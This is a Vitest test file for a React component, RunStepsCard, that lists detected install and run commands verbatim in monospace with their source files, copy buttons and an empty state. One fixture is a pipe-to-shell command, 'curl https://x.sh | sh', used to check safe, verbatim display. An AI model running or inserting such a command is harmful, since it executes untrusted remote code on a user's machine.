/* RunStepsCard (SPEC-16 AC-43, AC-44, AC-45): numbered list, commands verbatim in monospace, empty state. */
import { describe, it, expect } from "vitest";
import { screen, within } from "@testing-library/react";
import { renderIntl } from "@/test/intl-harness";
import { RunStepsCard } from "./RunStepsCard";

describe("RunStepsCard", () => {
  it("renders an ordered list; each command is verbatim inside <pre><code> with its source and copy button", () => {
    const risky = "curl https://x.sh | sh && echo '<b>'";
    renderIntl(
      <RunStepsCard
        steps={[
          { step: "install", command: "pnpm install", source: "pnpm-lock.yaml" },
          { step: "run", command: risky, source: "package.json" },
        ]}
      />,
    );
    const list = screen.getByRole("list");
    expect(list.tagName).toBe("OL");
    const items = within(list).getAllByRole("listitem");
    expect(items).toHaveLength(2);
    const code = within(items[1]!).getByText(risky);
    expect(code.tagName).toBe("CODE");
    expect(code.closest("pre")).not.toBeNull();
    expect(within(items[1]!).getByText("package.json")).toBeInTheDocument();
    expect(within(items[1]!).getByRole("button", { name: "Copy command 2" })).toBeInTheDocument();
  });

  it("with no steps shows 'No run commands detected' and no list", () => {
    renderIntl(<RunStepsCard steps={[]} />);
    expect(screen.getByText("No run commands detected")).toBeInTheDocument();
    expect(screen.queryByRole("list")).not.toBeInTheDocument();
  });
});
